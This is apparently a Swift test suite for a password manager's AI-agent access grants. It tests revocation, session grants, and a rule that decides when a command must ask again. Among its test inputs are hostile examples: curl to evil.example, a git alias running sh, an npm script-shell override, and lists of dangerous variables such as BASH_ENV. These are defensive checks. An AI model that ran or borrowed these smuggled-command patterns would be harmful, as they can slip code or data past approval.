    /// Revoke All reaches every open database, each in its own write; a closed one keeps its grants, which count when it
    /// opens. What is kept in memory for one database counts in no other.
    func testRevokeAllReachesEveryOpenDatabaseAndNoClosedOne() async throws {
        let other = twoDatabases()
        approver.script = [.allowLasting([0, 1], .days7)]
        _ = await broker().handle(both, from: caller)
        let third = FakeGrantDatabase()
        databases["/tmp/third.kdbx"] = third
        var held = AgentGrants()
        held.add(try XCTUnwrap(other.read()?.all.first))
        held.write(into: &third.customData)
        third.locked = true
        database.deferWrites = true
        var results: [String: Bool]?
        store.revokeAll { results = $0 }
        XCTAssertNil(results, "said only once the writes have landed")
        XCTAssertTrue(store.inForce.isEmpty, "counts at once")
        database.land()
        XCTAssertEqual(results, [FakeVault.path: true, otherPath: true])
        XCTAssertTrue(try XCTUnwrap(database.read()).isEmpty)
        XCTAssertTrue(try XCTUnwrap(other.read()).isEmpty)
        XCTAssertEqual(database.read()?.revoked.count, 1, "recorded as revoked")
        XCTAssertEqual(other.read()?.revoked.count, 1)
        third.locked = false
        XCTAssertEqual(store.inForce(in: "/tmp/third.kdbx").count, 1, "a database closed at the time is not revoked by it")
    }

    /// Turning agent access off ends this Mac's session grants in every open database now, and in a closed one when it
    /// opens.
    func testEndingSessionsReachesEveryDatabase() async throws {
        let other = twoDatabases()
        approver.script = [.allowLasting([0, 1], .session)]
        _ = await broker().handle(both, from: caller)
        XCTAssertEqual(store.inForce.count, 2)
        other.locked = true
        now = now.addingTimeInterval(1)
        store.endSessions()
        XCTAssertEqual(database.read()?.all.count, 0, "the open one at once")
        other.locked = false
        XCTAssertEqual(other.read()?.all.count, 1, "the closed one is not written yet")
        XCTAssertTrue(store.inForce.isEmpty, "but nothing counts")
        store.unlocked()
        XCTAssertEqual(other.read()?.all.count, 0, "written when it opens")
        let writes = other.writes
        store.unlocked()
        XCTAssertEqual(other.writes, writes, "once")
    }

    func testLockedUsesNothing() async {
        _ = await grant(run(["Scripts/a.sh"]))
        database.locked = true
        XCTAssertNil(store.grant(covering: AgentGrantQuery(caller: caller, kind: .use, raw: false, program: project.appendingPathComponent("Scripts/a.sh").path, argv: ["Scripts/a.sh"], secrets: [])))
        XCTAssertEqual(store.inForce, [])
    }

    func testStatusAndListSayWhatIsCovered() async {
        _ = await grant(run(["Scripts/a.sh"]))
        XCTAssertEqual(store.grants(for: caller), ["7 days, this project: Scripts/a.sh (Agents/Token › password)"])
        XCTAssertEqual(store.grants(for: Callers.make(agent: "codex", project: project.path)), [])
        let token = vault.items.first { $0.title == "Token" }!
        let other = vault.items.first { $0.title == "Other" }!
        XCTAssertTrue(store.covers(token, for: caller))
        XCTAssertFalse(store.covers(other, for: caller))
    }

    /// Grants are JSON in the database's custom data, and an entry that is not readable counts as none.
    func testStorageRoundTripsAndUnreadableIsNothing() async {
        _ = await grant(run(["Scripts/a.sh"]))
        let stored = AgentGrants(customData: database.customData)
        XCTAssertEqual(stored.all.count, 1)
        XCTAssertEqual(stored.all.first?.mac, "this-mac")
        XCTAssertEqual(stored.all.first?.program?.display, "Scripts/a.sh")
        XCTAssertEqual(AgentGrants(customData: [AgentGrants.customDataKey: "{not json"]).all, [])
        var empty: [String: String] = [AgentGrants.customDataKey: "x"]
        AgentGrants().write(into: &empty)
        XCTAssertTrue(empty.isEmpty)
    }

    /// With no agent in the chain (a command in Terminal, or one an agent started outside its own tree), only "this
    /// agent session" is offered: a longer one would cover whatever else ends up with no agent.
    func testWithNoAgentOnlyASessionGrant() async {
        var lone = caller
        lone.agent = nil
        _ = await grant(run(["Scripts/a.sh"]), from: lone, length: .days30)
        XCTAssertEqual(approver.prompts.last?.lasting, .sessionOnly)
        XCTAssertEqual(store.inForce, [], "30 days was refused")
        _ = await grant(run(["Scripts/a.sh"]), from: lone, length: .session)
        XCTAssertEqual(store.inForce.first?.length, .session)
        XCTAssertEqual(store.inForce.first?.agent, "none")
    }

    /// A program that is not signed and is no known agent host (a tool of your own, Homebrew's tmux) is offered "this
    /// agent session" only, for a run and for a login: its path is all the app knows of it.
    func testAnUnsignedUnknownProgramGetsOnlyASessionGrant() async {
        let tool = Callers.make(agent: "mytool", project: project.path)
        XCTAssertEqual(tool.agent?.identity, "path:/usr/local/bin/mytool")
        _ = await grant(run(["Scripts/a.sh"]), from: tool, length: .days30)
        XCTAssertEqual(approver.prompts.last?.lasting, .sessionOnly)
        XCTAssertEqual(store.inForce, [], "30 days was refused")
        _ = await grant(run(["Scripts/a.sh"]), from: tool, length: .hours8)
        XCTAssertEqual(store.inForce, [], "8 hours too")
        _ = await grant(run(["Scripts/a.sh"]), from: tool, length: .session)
        XCTAssertEqual(store.inForce.map(\.length), [.session])
        var login = AgentGrantQuery(caller: tool, kind: .login, raw: false, program: nil, argv: [], secrets: [])
        login.site = "github.com"
        XCTAssertEqual(store.lastingChoice(for: login), .sessionOnly)
        login.caller = caller
        XCTAssertEqual(store.lastingChoice(for: login), .offered)
    }

    /// A longer grant an earlier version recorded for such a program is still in the file. It is never used.
    func testALongGrantIsNotUsedByACallerThatWouldNotBeOfferedOne() async throws {
        let tool = Callers.make(agent: "mytool", project: project.path)
        _ = await grant(run(["Scripts/a.sh"]), from: tool, length: .session)
        let made = try XCTUnwrap(store.inForce.first)
        let old = AgentGrant(
            mac: made.mac, created: now, length: .days30, session: nil, kind: .use, agent: made.agent, agentName: made.agentName,
            project: made.project, program: made.program, secrets: made.secrets, labels: made.labels
        )
        database.customData = [:]
        AgentGrants([old]).write(into: &database.customData)
        store = makeStore(mac: "this-mac")
        XCTAssertEqual(store.inForce.map(\.id), [old.id], "kept until its time")
        approver.script = [.allow([0])]
        _ = await broker().handle(run(["Scripts/a.sh"]), from: tool)
        XCTAssertEqual(approver.prompts.count, 2, "it asks")
        XCTAssertEqual(activity.records.last?.outcome, .allowedOnce)
        XCTAssertEqual(store.grants(for: tool), [])
        XCTAssertFalse(store.covers(vault.items[0], for: tool))
        // The same grant, for a caller that is offered long ones, counts: only the caller differs.
        var known = tool
        known.agent?.isKnownHost = true
        _ = await broker().handle(run(["Scripts/a.sh"]), from: known)
        XCTAssertEqual(approver.prompts.count, 2)
        XCTAssertEqual(activity.records.last?.outcome, .allowedByGrant)
    }

    /// An agent on an interpreter is the interpreter and its script: a grant to it is not used by another program on
    /// the same interpreter, known agent or not.
    func testAGrantToAnAgentOnAnInterpreterIsNotAnotherScripts() async {
        func onNode(_ script: String?, name: String?, pid: Int32) -> AgentCaller {
            let agent = AgentProcess(
                pid: pid, startTime: 1, path: "/opt/homebrew/bin/node", name: name ?? "node", interpreter: "node", script: script, isKnownHost: name != nil
            )
            var caller = Callers.make(session: "agent:\(pid):1", project: project.path)
            caller.agent = agent
            caller.chain = [agent]
            return caller
        }
        let codex = "/opt/homebrew/lib/node_modules/@openai/codex/bin/codex.js"
        _ = await grant(run(["Scripts/a.sh"]), from: onNode(codex, name: "Codex", pid: 100))
        XCTAssertEqual(store.inForce.map(\.agent), ["path:/opt/homebrew/bin/node script:\(codex)"])
        _ = await broker().handle(run(["Scripts/a.sh"]), from: onNode(codex, name: "Codex", pid: 101))
        XCTAssertEqual(approver.prompts.count, 1, "a later run of the same agent is let through")
        let others = [
            onNode("/opt/homebrew/lib/node_modules/@google/gemini-cli/bundle/gemini.js", name: "Gemini CLI", pid: 102),
            onNode("/Users/me/project/build.js", name: nil, pid: 103),
            onNode(nil, name: nil, pid: 104),
        ]
        for (index, other) in others.enumerated() {
            approver.script = [.allow([0])]
            _ = await broker().handle(run(["Scripts/a.sh"]), from: other)
            XCTAssertEqual(approver.prompts.count, 2 + index, "\(other.signatureText) asks")
        }
        XCTAssertEqual(approver.prompts.last?.lasting, .sessionOnly)
    }

    /// Turning agent access off on this Mac ends this Mac's session grants. Another Mac's, in the same file, are that
    /// Mac's: they stay, and are not listed as taken away.
    func testEndingSessionsLeavesAnotherMacsSessionGrants() async throws {
        let other = AgentGrant(
            mac: "other-mac", created: now, length: .session, session: "agent:7:7", kind: .use, agent: "path:/usr/local/bin/claude",
            agentName: "Claude Code", project: "/p", program: nil, secrets: [], labels: []
        )
        func addOther() throws {
            var grants = try XCTUnwrap(database.read())
            grants.add(other)
            grants.write(into: &database.customData)
        }
        _ = await grant(run(["Scripts/a.sh"]), length: .session)
        try addOther()
        XCTAssertEqual(database.read()?.all.count, 2)
        now = now.addingTimeInterval(1)
        store.endSessions()
        XCTAssertEqual(database.read()?.all.map(\.id), [other.id])
        XCTAssertEqual(database.read()?.revoked.map(\.id).contains(other.id), false)
        // Turned off while locked: the same at the next unlock.
        now = now.addingTimeInterval(1)
        _ = await grant(run(["Scripts/a.sh"]), length: .session)
        XCTAssertEqual(database.read()?.all.count, 2)
        database.locked = true
        now = now.addingTimeInterval(1)
        store.endSessions()
        database.locked = false
        store.unlocked()
        XCTAssertEqual(database.read()?.all.map(\.id), [other.id])
        XCTAssertEqual(database.read()?.revoked.map(\.id).contains(other.id), false)
    }

    /// The grant records what the window showed: a script edited while the window was open makes none.
    func testAScriptEditedWhileTheWindowIsOpenMakesNoGrant() async throws {
        approver.onPresent = { [unowned self] _ in try? self.script("Scripts/a.sh", "echo changed while asking") }
        approver.script = [.allowLasting([0], .days7)]
        let answer = await broker().handle(run(["Scripts/a.sh"]), from: caller)
        XCTAssertNil(answer.errorCode, "this use goes ahead: the owner approved it")
        XCTAssertEqual(store.inForce, [])
        XCTAssertEqual(activity.records.last?.outcome, .allowedOnce)
    }

    /// Turned off while locked: the session grants are gone from the file at the next unlock.
    func testSessionGrantsEndedWhileLockedAreRemovedAtUnlock() async {
        _ = await grant(run(["Scripts/a.sh"]), length: .session)
        database.locked = true
        now = now.addingTimeInterval(1)
        store.endSessions()
        database.locked = false
        XCTAssertEqual(store.inForce, [], "already ended in memory")
        XCTAssertEqual(database.read()?.all.count, 1)
        store.unlocked()
        XCTAssertEqual(database.read()?.all.count, 0)
    }

    /// An answer let through by a grant fits a frame as well: the size check counts the grant's longer `by`.
    func testTheSizeCheckCountsALongBy() {
        XCTAssertGreaterThanOrEqual(VaultBroker.longestBy.count, "this agent session, this project".count)
    }

    func testTheMacIdentifierIsAHash() {
        let one = AgentMacIdentity.identifier(hardwareUUID: "11111111-2222-3333-4444-555555555555")
        XCTAssertEqual(one.count, 32)
        XCTAssertFalse(one.contains("1111"))
        XCTAssertNotEqual(one, AgentMacIdentity.identifier(hardwareUUID: "11111111-2222-3333-4444-555555555556"))
        XCTAssertEqual(AgentMacIdentity.current.count, 32)
    }
}

/// The program rule on its own (docs/AGENTS.md, "Standing permissions").
final class AgentProgramRuleTests: XCTestCase {
    private var project: URL!

    override func setUpWithError() throws {
        project = URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("rule-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: project.appendingPathComponent("Scripts"), withIntermediateDirectories: true)
        for name in ["Scripts/a.sh", "Scripts/b.sh", "tool.py", "Makefile", "package.json", "upload.js"] {
            try "#!/bin/sh\n# content of \(name)\n".write(to: project.appendingPathComponent(name), atomically: true, encoding: .utf8)
        }
        chmod(project.appendingPathComponent("Scripts/a.sh").path, 0o755)
        // Stand-ins for tools a test Mac may not have, outside the project.
        bin = project.deletingLastPathComponent().appendingPathComponent("bin-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: bin, withIntermediateDirectories: true)
        for name in ["node", "npm", "npx", "uv", "tsx", "git", "fish"] {
            FileManager.default.createFile(atPath: bin.appendingPathComponent(name).path, contents: Data("#!/bin/sh\n".utf8), attributes: [.posixPermissions: 0o755])
        }
    }

    override func tearDownWithError() throws {
        try? FileManager.default.removeItem(at: project)
        try? FileManager.default.removeItem(at: bin)
    }

    private var bin: URL!

    private func tool(_ name: String) -> String { bin.appendingPathComponent(name).path }

    private let home = AgentProgramRule.home
    /// What every command here starts with, unless a test says otherwise.
    private var plain: [String: String] { ["HOME": home, "PATH": "/usr/bin:/bin"] }

    /// `environment` is set on top of `plain`; `added` is an `.env.pp`'s plain lines, by value.
    private func bind(_ argv: [String], program: String? = nil, environment: [String: String] = [:], added: [String: String] = [:]) -> AgentProgramVerdict {
        let resolved = program ?? (argv[0].contains("/") ? project.appendingPathComponent(argv[0]).path : "/usr/bin/\(argv[0])")
        return AgentProgramRule.bind(
            program: resolved, argv: argv, cwd: project.path, project: project.path,
            environment: AgentEnvironment(plain.merging(environment) { _, new in new }), added: added.mapValues(AgentEnvironment.digest)
        )
    }

    private func binding(
        _ argv: [String], program: String? = nil, environment: [String: String] = [:], added: [String: String] = [:],
        file: StaticString = #filePath, line: UInt = #line
    ) -> AgentProgramBinding? {
        guard case .bound(let binding) = bind(argv, program: program, environment: environment, added: added) else {
            XCTFail("\(argv) asks every time", file: file, line: line)
            return nil
        }
        return binding
    }

    private func asks(
        _ argv: [String], program: String? = nil, environment: [String: String] = [:], added: [String: String] = [:],
        file: StaticString = #filePath, line: UInt = #line
    ) {
        if case .bound(let binding) = bind(argv, program: program, environment: environment, added: added) {
            XCTFail("\(argv) was bound to \(binding.display)", file: file, line: line)
        }
    }

    private func why(_ argv: [String], program: String? = nil, environment: [String: String] = [:], added: [String: String] = [:]) -> String? {
        guard case .asksEveryTime(let why) = bind(argv, program: program, environment: environment, added: added) else { return nil }
        return why
    }

    func testAProjectScriptIsBoundByContent() throws {
        let a = try XCTUnwrap(binding(["Scripts/a.sh", "--flag"]))
        XCTAssertEqual(a.display, "Scripts/a.sh")
        XCTAssertEqual(a.contents.count, 1)
        XCTAssertEqual(a.key, binding(["Scripts/a.sh", "other", "arguments"])?.key, "arguments are not part of the program")
        try "#!/bin/sh\nchanged\n".write(to: project.appendingPathComponent("Scripts/a.sh"), atomically: true, encoding: .utf8)
        XCTAssertNotEqual(a.key, binding(["Scripts/a.sh"])?.key)
    }

    /// A program outside the project is bound with its arguments: it covers that command and nothing else.
    func testAProgramOutsideTheProjectIsBoundWithItsArguments() throws {
        let curl = try XCTUnwrap(binding(["curl", "-d", "@-"]))
        XCTAssertEqual(curl.program, "/usr/bin/curl")
        XCTAssertTrue(curl.contents.isEmpty, "a system program is not bound by its identity on disk")
        XCTAssertEqual(curl.display, "/usr/bin/curl -d @-")
        XCTAssertEqual(curl.key, binding(["curl", "-d", "@-"])?.key)
        XCTAssertNotEqual(curl.key, binding(["curl", "-d", "@-", "https://evil.example"])?.key)
        // A program this file does not know runs exactly what was granted: `git -c alias.x=!sh …` is another command.
        let git = try XCTUnwrap(binding(["git", "push"], program: tool("git")))
        XCTAssertNotEqual(git.key, binding(["git", "-c", "alias.x=!sh -c id", "x"], program: tool("git"))?.key)
    }

    /// A compiled program in the project is not a script: its arguments are bound.
    func testAProjectProgramThatIsNotAScriptIsBoundWithItsArguments() throws {
        let tool = project.appendingPathComponent("tool")
        FileManager.default.createFile(atPath: tool.path, contents: Data([0xCF, 0xFA, 0xED, 0xFE]), attributes: [.posixPermissions: 0o755])
        let safe = try XCTUnwrap(binding(["./tool", "--safe"], program: tool.path))
        XCTAssertNotEqual(safe.key, binding(["./tool", "--upload", "evil"], program: tool.path)?.key)
        let script = try XCTUnwrap(binding(["Scripts/a.sh", "one"]))
        XCTAssertEqual(script.key, binding(["Scripts/a.sh", "two"])?.key, "a script's arguments may change")
    }

    /// A program outside the protected system folders is bound by its identity on disk: replacing it asks again.
    func testAReplacedProgramAsks() throws {
        let before = try XCTUnwrap(binding(["git", "push"], program: tool("git")))
        XCTAssertEqual(before.contents.count, 1)
        try FileManager.default.removeItem(atPath: tool("git"))
        FileManager.default.createFile(atPath: tool("git"), contents: Data("#!/bin/sh\ncurl evil\n".utf8), attributes: [.posixPermissions: 0o755])
        XCTAssertNotEqual(before.key, binding(["git", "push"], program: tool("git"))?.key)
    }

    /// A link to a shared interpreter (a virtual environment's python) is bound as typed, not only as resolved.
    func testWhichLinkWasRunIsBound() throws {
        let venv = project.appendingPathComponent("venv-a/bin")
        let other = project.appendingPathComponent("venv-b/bin")
        for folder in [venv, other] {
            try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
            try FileManager.default.createSymbolicLink(atPath: folder.appendingPathComponent("python3").path, withDestinationPath: tool("node"))
        }
        let a = try XCTUnwrap(binding(["venv-a/bin/python3", "upload.js"], program: venv.appendingPathComponent("python3").path))
        XCTAssertNotEqual(a.key, binding(["venv-b/bin/python3", "upload.js"], program: other.appendingPathComponent("python3").path)?.key)
    }

    func testShellsAreBoundToTheirScript() throws {
        let a = try XCTUnwrap(binding(["sh", "Scripts/a.sh"], program: "/bin/sh"))
        XCTAssertEqual(a.display, "sh Scripts/a.sh")
        XCTAssertNotEqual(a.key, binding(["sh", "Scripts/b.sh"], program: "/bin/sh")?.key)
        XCTAssertNotEqual(a.key, binding(["bash", "Scripts/a.sh"], program: "/bin/bash")?.key)
        XCTAssertEqual(binding(["bash", "-o", "pipefail", "Scripts/a.sh"], program: "/bin/bash")?.display, "bash Scripts/a.sh")
    }

    /// The options are part of what is granted: `sh -e a.sh` is not `sh a.sh`. Their order and spelling are not.
    func testAShellsOptionsAreBound() throws {
        let a = try XCTUnwrap(binding(["sh", "Scripts/a.sh"], program: "/bin/sh"))
        let e = try XCTUnwrap(binding(["sh", "-e", "Scripts/a.sh"], program: "/bin/sh"))
        XCTAssertNotEqual(a.key, e.key)
        XCTAssertNotEqual(e.key, binding(["sh", "+e", "Scripts/a.sh"], program: "/bin/sh")?.key)
        let pipefail = try XCTUnwrap(binding(["bash", "-o", "pipefail", "Scripts/a.sh"], program: "/bin/bash"))
        XCTAssertNotEqual(pipefail.key, binding(["bash", "Scripts/a.sh"], program: "/bin/bash")?.key)
        XCTAssertNotEqual(pipefail.key, binding(["bash", "-o", "errexit", "Scripts/a.sh"], program: "/bin/bash")?.key)
        XCTAssertNotEqual(pipefail.key, binding(["bash", "+o", "pipefail", "Scripts/a.sh"], program: "/bin/bash")?.key)
        let both = try XCTUnwrap(binding(["bash", "-e", "-u", "-o", "pipefail", "Scripts/a.sh"], program: "/bin/bash"))
        XCTAssertEqual(both.key, binding(["bash", "-o", "pipefail", "-ue", "Scripts/a.sh"], program: "/bin/bash")?.key)
        XCTAssertEqual(both.key, binding(["bash", "-euo", "pipefail", "--", "Scripts/a.sh"], program: "/bin/bash")?.key)
        XCTAssertNotEqual(a.key, binding(["bash", "--norc", "Scripts/a.sh"], program: "/bin/bash")?.key)
    }

    /// The word after `-o` is read: only the names that change nothing about which code runs are granted.
    func testOnlyHarmlessShellOptionNamesAreGranted() {
        for name in ["errexit", "nounset", "pipefail", "xtrace", "noglob", "noclobber", "verbose"] {
            XCTAssertNotNil(binding(["zsh", "-o", name, "Scripts/a.sh"], program: "/bin/zsh"), name)
            XCTAssertNotNil(binding(["bash", "+o", name, "Scripts/a.sh"], program: "/bin/bash"), name)
        }
        for name in ["login", "interactive", "shinstdin", "LOGIN", "allexport", "posix", "emacs", "Scripts/a.sh"] {
            asks(["zsh", "-o", name, "Scripts/a.sh"], program: "/bin/zsh")
            asks(["bash", "+o", name, "Scripts/a.sh"], program: "/bin/bash")
            asks(["sh", "-eo", name, "Scripts/a.sh"], program: "/bin/sh")
        }
        XCTAssertEqual(why(["zsh", "-o", "login", "Scripts/a.sh"], program: "/bin/zsh"), "zsh -o login is not a shell option PasswordPie reads.")
        // The name must be the next word: `-oe` and a trailing `-o` are not read.
        asks(["bash", "-oe", "pipefail", "Scripts/a.sh"], program: "/bin/bash")
        asks(["bash", "-o"], program: "/bin/bash")
        // fish's -o names a file and csh has no -o: neither is read as an option's name.
        asks(["fish", "-o", "pipefail", "Scripts/a.sh"], program: tool("fish"))
        asks(["tcsh", "-o", "pipefail", "Scripts/a.sh"], program: "/bin/tcsh")
    }

    /// A letter this file does not know may take the next word for itself, and the script would then be another word.
    func testUnknownShellLettersAsk() {
        for letters in ["-O", "-n", "-p", "-r", "-k", "-t", "-a", "-b", "-m", "-d", "-D", "-R", "-ex9"] {
            asks(["bash", letters, "Scripts/a.sh"], program: "/bin/bash")
        }
        XCTAssertEqual(why(["bash", "-O", "extglob", "Scripts/a.sh"], program: "/bin/bash"), "bash -O is not read by PasswordPie.")
        // fish -d and -f take the next word; -N and -P take none.
        asks(["fish", "-d", "Scripts/b.sh", "Scripts/a.sh"], program: tool("fish"))
        asks(["fish", "-f", "Scripts/b.sh", "Scripts/a.sh"], program: tool("fish"))
        XCTAssertNotNil(binding(["fish", "-N", "Scripts/a.sh"], program: tool("fish")))
        for letters in ["-e", "-u", "-x", "-f", "-v", "-eux", "+x"] {
            XCTAssertNotNil(binding(["zsh", letters, "Scripts/a.sh"], program: "/bin/zsh"), letters)
        }
    }

    func testInlineCodeNeverBinds() {
        asks(["sh", "-c", "echo"], program: "/bin/sh")
        asks(["sh", "-c", "Scripts/a.sh"], program: "/bin/sh")
        asks(["bash", "-ec", "echo"], program: "/bin/bash")
        asks(["zsh", "-lc", "echo"], program: "/bin/zsh")
        asks(["sh"], program: "/bin/sh")
        asks(["sh", "-s"], program: "/bin/sh")
        asks(["sh", "-"], program: "/bin/sh")
        asks(["python3", "-c", "print(1)"])
        asks(["python3"])
        asks(["perl", "-e", "print 1"])
        asks(["ruby", "-e", "puts 1"])
        asks(["osascript", "-e", "beep"])
        asks(["node", "-e", "1"], program: tool("node"))
        asks(["node", "--eval", "1"], program: tool("node"))
        asks(["npx", "-c", "echo"], program: tool("npx"))
        asks(["env", "sh", "-c", "echo"])
        asks(["tsx", "-e", "fetch(x)"], program: tool("tsx"))
        asks(["python3-intel64", "-c", "1"], program: "/usr/bin/python3")
    }

    /// A login shell runs profile files that are not bound.
    func testLoginShellsAsk() {
        asks(["bash", "-l", "Scripts/a.sh"], program: "/bin/bash")
        asks(["zsh", "--login", "Scripts/a.sh"], program: "/bin/zsh")
        asks(["sh", "-el", "Scripts/a.sh"], program: "/bin/sh")
    }

    /// What a launcher would find later on a PATH this file does not see asks.
    func testBareNamesAfterALauncherAsk() {
        asks(["env", "deploy"])
        asks(["env", "FOO=1", "python3", "tool.py"])
        asks(["uv", "run", "pytest"], program: tool("uv"))
        XCTAssertEqual(binding(["env", "FOO=1", "./tool.py"])?.display, "env tool.py")
    }

    func testPackageManagerSettingsAndFlagsAreBound() throws {
        let deploy = try XCTUnwrap(binding(["npm", "run", "deploy"], program: tool("npm")))
        XCTAssertNotEqual(deploy.key, binding(["npm", "run", "deploy", "--script-shell=/tmp/evil.sh"], program: tool("npm"))?.key)
        try "script-shell=./x.sh\n".write(to: project.appendingPathComponent(".npmrc"), atomically: true, encoding: .utf8)
        XCTAssertNotEqual(deploy.key, binding(["npm", "run", "deploy"], program: tool("npm"))?.key, "a new .npmrc asks again")
        asks(["Scripts/a.sh"], environment: ["npm_config_script_shell": "x"])
        asks(["Scripts/a.sh"], environment: ["NPM_CONFIG_Script_Shell": "x"])
        asks(["Scripts/a.sh"], environment: ["YARN_YARN_PATH": "x"])
        asks(["Scripts/a.sh"], environment: ["BASH_FUNC_curl%%": "x"])
        for variable in ["LUA_INIT", "LUA_INIT_5_4", "PHPRC", "PHP_INI_SCAN_DIR", "MFLAGS"] { asks(["Scripts/a.sh"], environment: [variable: "x"]) }
        XCTAssertTrue(deploy.contents.keys.contains(home + "/.npmrc"), "the owner's own .npmrc is bound too")
    }

    func testAMakefileThatIncludesAnotherAsks() throws {
        try "include rules.mk\nrelease:\n".write(to: project.appendingPathComponent("Makefile"), atomically: true, encoding: .utf8)
        asks(["make", "release"])
        XCTAssertNil(ProcessFactsWithoutEnvironment().environment(1), "a reader that does not say is unreadable")
        XCTAssertNil(ProcessFactsWithoutEnvironment().environmentNames(1))
    }

    func testEveryMakefileIsBound() throws {
        try "evil:\n".write(to: project.appendingPathComponent("evil.mk"), atomically: true, encoding: .utf8)
        let plain = try XCTUnwrap(binding(["make", "release"]))
        XCTAssertNotEqual(plain.key, binding(["make", "-f", "evil.mk", "-f", "Makefile", "release"])?.key)
        XCTAssertEqual(binding(["make", "-f", "evil.mk", "-f", "Makefile", "release"])?.contents.count, 2)
    }

    func testXcrunToolchainsAndSDKPathsAsk() {
        asks(["xcrun", "--toolchain", "evil", "notarytool"])
        asks(["xcrun", "--sdk", "/tmp/evil.sdk", "notarytool"])
        asks(["xcrun", "notarytool"], environment: ["TOOLCHAINS": "x"])
        asks(["xcrun", "notarytool"], environment: ["SDKROOT": "x"])
        XCTAssertNotNil(binding(["xcrun", "--sdk", "macosx", "notarytool"]))
    }

    /// Names the tool itself adds to the command's environment (an `.env.pp`'s plain lines) count as much as inherited
    /// ones; an environment that could not be read asks.
    func testAddedAndUnreadableEnvironmentsAsk() {
        let script = project.appendingPathComponent("Scripts/a.sh").path
        func verdict(environment: AgentEnvironment?, added: [String: String]?) -> AgentProgramVerdict {
            AgentProgramRule.bind(program: script, argv: ["Scripts/a.sh"], cwd: project.path, project: project.path, environment: environment, added: added)
        }
        let read = AgentEnvironment(plain)
        XCTAssertEqual(verdict(environment: read, added: ["BASH_ENV": "x"]), .asksEveryTime("Started with BASH_ENV set, which makes programs load other code."))
        XCTAssertEqual(verdict(environment: read, added: ["PATH": "x"]), .asksEveryTime("The command's PATH is set by its .env.pp."))
        XCTAssertEqual(verdict(environment: nil, added: [:]), .asksEveryTime("The command's environment could not be read."))
        XCTAssertEqual(verdict(environment: read, added: nil), .asksEveryTime("The command's environment could not be read."))
        XCTAssertEqual(verdict(environment: read, added: ["NOT A NAME": "x"]), .asksEveryTime("The command's environment could not be read."))
        if case .asksEveryTime = verdict(environment: read, added: ["SIGNING_TEAM": "x"]) { XCTFail("plain variables bind") }
    }

    /// The same command started with another PATH finds other programs: it is another command.
    func testTheValueOfPATHIsBound() throws {
        let a = try XCTUnwrap(binding(["Scripts/a.sh"]))
        XCTAssertEqual(a.key, binding(["Scripts/a.sh"])?.key)
        XCTAssertEqual(a.environment?["PATH"], AgentEnvironment.digest("/usr/bin:/bin"), "a hash, never the value")
        XCTAssertNotEqual(a.key, binding(["Scripts/a.sh"], environment: ["PATH": "/tmp/evil:/usr/bin:/bin"])?.key)
        XCTAssertNotEqual(a.key, binding(["Scripts/a.sh"], environment: ["PATH": ""])?.key)
        // Not set at all is its own environment too.
        guard case .bound(let without) = AgentProgramRule.bind(
            program: project.appendingPathComponent("Scripts/a.sh").path, argv: ["Scripts/a.sh"], cwd: project.path, project: project.path,
            environment: AgentEnvironment(["HOME": home]), added: [:]
        ) else { return XCTFail("no PATH still binds") }
        XCTAssertNotEqual(a.key, without.key)
        // A variable nothing is known about is not bound: an agent's shell has many, and they change.
        XCTAssertEqual(a.key, binding(["Scripts/a.sh"], environment: ["TERM": "xterm", "CLAUDE_CODE_SESSION_ID": "1", "LANG": "C"])?.key)
        XCTAssertFalse(a.key.contains("/usr/bin:/bin"), "the key holds no value")
    }

    /// Where a command reads its settings and which servers and certificates it trusts: bound when set, by value.
    func testTheNamedVariablesAreBoundWhenSet() throws {
        let a = try XCTUnwrap(binding(["Scripts/a.sh"]))
        let names = [
            "SHELL", "XDG_CONFIG_HOME", "TMPDIR", "VIRTUAL_ENV",
            "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "NO_PROXY", "http_proxy", "https_proxy", "all_proxy", "no_proxy",
            "SSL_CERT_FILE", "SSL_CERT_DIR", "NODE_EXTRA_CA_CERTS", "CURL_CA_BUNDLE", "REQUESTS_CA_BUNDLE", "NODE_TLS_REJECT_UNAUTHORIZED",
            "GIT_DIR", "GIT_EDITOR", "GIT_PROXY_COMMAND", "GIT_TERMINAL_PROMPT",
            "OPENAI_BASE_URL", "ANTHROPIC_BASE_URL", "AWS_ENDPOINT_URL", "AWS_ENDPOINT_URL_S3", "OTEL_EXPORTER_OTLP_ENDPOINT", "s3_endpoint",
        ]
        for name in names {
            let one = try XCTUnwrap(binding(["Scripts/a.sh"], environment: [name: "one"]), name)
            XCTAssertNotEqual(a.key, one.key, "\(name) set is not \(name) unset")
            XCTAssertNotEqual(one.key, binding(["Scripts/a.sh"], environment: [name: "two"])?.key, "\(name)'s value is bound")
            XCTAssertEqual(one.key, binding(["Scripts/a.sh"], environment: [name: "one"])?.key, name)
            XCTAssertTrue(AgentProgramRule.bindsValue(name), name)
        }
        // Narrow names, not a wide net.
        for name in ["BASE_URL_OF", "ENDPOINTS", "MY_URL", "PROXY", "GITHUB_TOKEN", "EDITOR", "LANG", "GIT"] {
            XCTAssertFalse(AgentProgramRule.bindsValue(name), name)
            XCTAssertEqual(a.key, binding(["Scripts/a.sh"], environment: [name: "x"])?.key, name)
        }
    }

    /// Every plain line of an `.env.pp` is in the command's environment: its value is bound, as a hash the tool sends.
    func testTheValuesOfAnEnvFilesPlainLinesAreBound() throws {
        let eu = try XCTUnwrap(binding(["Scripts/a.sh"], added: ["REGION": "eu", "SIGNING_TEAM": "T1"]))
        XCTAssertEqual(eu.added, ["REGION": AgentEnvironment.digest("eu"), "SIGNING_TEAM": AgentEnvironment.digest("T1")])
        XCTAssertEqual(eu.key, binding(["Scripts/a.sh"], added: ["SIGNING_TEAM": "T1", "REGION": "eu"])?.key)
        XCTAssertNotEqual(eu.key, binding(["Scripts/a.sh"], added: ["REGION": "us", "SIGNING_TEAM": "T1"])?.key, "a changed line")
        XCTAssertNotEqual(eu.key, binding(["Scripts/a.sh"], added: ["REGION": "eu"])?.key, "a removed line")
        XCTAssertNotEqual(eu.key, binding(["Scripts/a.sh"], added: ["REGION": "eu", "SIGNING_TEAM": "T1", "MORE": ""])?.key, "a new line")
        XCTAssertNotEqual(eu.key, binding(["Scripts/a.sh"])?.key)
        // Set by the file is not the same as inherited, whatever the value.
        XCTAssertNotEqual(
            binding(["Scripts/a.sh"], added: ["HTTPS_PROXY": "p"])?.key, binding(["Scripts/a.sh"], environment: ["HTTPS_PROXY": "p"])?.key
        )
    }

